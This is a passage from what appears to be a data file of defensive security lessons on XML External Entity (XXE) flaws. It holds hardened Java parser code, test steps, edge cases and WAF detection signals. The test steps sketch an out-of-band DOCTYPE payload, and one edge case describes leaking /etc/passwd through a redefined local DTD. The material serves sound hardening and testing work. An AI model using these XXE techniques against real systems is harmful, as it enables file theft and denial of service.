  dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
  dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
  dbf.setXIncludeAware(false);
  dbf.setExpandEntityReferences(false);
  dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
  dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
  return dbf.newDocumentBuilder().parse(xmlStream);
}`,
        annotation:
          "Combining `FEATURE_SECURE_PROCESSING`, `disallow-doctype-decl`, disabled XInclude, and empty `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` blocks external entities, Billion Laughs DoS, and nested fragment inclusions.",
      },
      walkthrough: [
        "Identify every XML ingestion surface: API XML bodies, SOAP endpoints, SAML assertions, RSS importers, SVG image processors, and XLSX/DOCX uploads.",
        "Test classic <!DOCTYPE ... SYSTEM 'http://<oast-id>/'> first, then test parameter entities (%dtd;) and <xi:include> inside XML nodes.",
        "Verify parser configuration across all factories (DocumentBuilderFactory, SAXParserFactory, XMLInputFactory, TransformerFactory).",
        "Confirm remediation by submitting both an XXE payload and a Billion Laughs recursive entity payload and asserting immediate parser rejection.",
      ],
    },
    caveats: [
      {
        title: "Disabling external entities alone leaves Billion Laughs DoS intact",
        detail:
          "If internal DTDs remain enabled, a 1KB XML payload defining nested internal entities expands into gigabytes of RAM during parsing; always set disallow-doctype-decl to true.",
      },
      {
        title: "XML lives inside non-.xml file uploads",
        detail:
          "Office documents (.docx, .xlsx, .pptx) are ZIP archives containing XML files, and .svg images are XML documents; server-side parsers processing uploads routinely trigger XXE.",
      },
      {
        title: "Java TransformerFactory and SchemaFactory have separate flags",
        detail:
          "Hardening DocumentBuilderFactory does not protect XMLInputFactory (StAX), TransformerFactory, or Validator; each factory requires explicit ACCESS_EXTERNAL_DTD='' and ACCESS_EXTERNAL_STYLESHEET='' hardening.",
      },
    ],
    edgeCases: [
      {
        title: "XXE Inside Uploaded SVG, XLSX, or DOCX Files",
        scenario:
          "An application accepts no XML API endpoints, yet lets users upload .svg avatars or .xlsx spreadsheets parsed by Apache POI / Batik / ImageMagick with DTDs enabled.",
        mitigation:
          "Configure upload processors with DTDs disabled (e.g., modern Apache POI defaults, hardened Batik/Inkscape sandboxing) or convert untrusted SVGs via isolated Firecracker/gVisor workers.",
      },
      {
        title: "Local Error-Based XXE Without Outbound Network Egress",
        scenario:
          "Strict egress firewalls block outbound HTTP/DNS callbacks, yet an attacker redefines a parameter entity inside an existing local DTD file on the host (e.g., /usr/share/yelp/dtd/docbookx.dtd) to leak /etc/passwd inside an XML error message.",
        mitigation:
          "Disallow all DOCTYPE declarations outright rather than relying solely on egress firewalls, and return generic parse-failure errors.",
      },
      {
        title: "SOAP and SAML Assertion Pre-Signature XXE",
        scenario:
          "A SAML SP parses incoming XML before validating the XML Digital Signature (XMLDSig), allowing XXE execution during initial DOM construction.",
        mitigation:
          "Hardening the underlying XML parser with disallow-doctype-decl=true must occur prior to SAML signature verification.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy logs",
        signal:
          "XML API requests or `.svg`/`.xml` uploads containing `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`, or `xi:include` declarations.",
      },
      {
        source: "Application parser error logs",
        signal:
          "Bursts of `SAXParseException` (`DOCTYPE is disallowed`) or entity-expansion limit errors clustered on XML or document-upload routes.",
      },
      {
        source: "Host / egress network telemetry",
        signal:
          "Unexpected outbound HTTP/DNS connections or sensitive file-read attempts originating from XML or document-processing worker processes.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a local Java or Python XML/SVG upload test service on `localhost` alongside PortSwigger XXE labs to compare vulnerable default parsers against hardened `DocumentBuilderFactory` and `defusedxml`.",
      tools: ["Burp Suite + Collaborator", "XXEinjector", "Semgrep", "Python defusedxml"],
      verificationSteps: [
        "Verify a local canary file is resolved by an unhardened parser and blocked immediately once `disallow-doctype-decl` is enabled.",
        "Submit an `<xi:include>` element inside a SOAP/XML body before and after disabling `XIncludeAware`, confirming the hardened parser ignores or rejects it.",
        "Send a nested-entity (Billion Laughs) test document to the hardened parser and verify instant rejection with minimal CPU/memory usage.",
        "Upload a crafted `.svg` file containing a `<!DOCTYPE` declaration to confirm non-`.xml` document processors enforce the same parser hardening.",
      ],
    },
    relatedIds: [13, 14, 16, 81],
  },
];
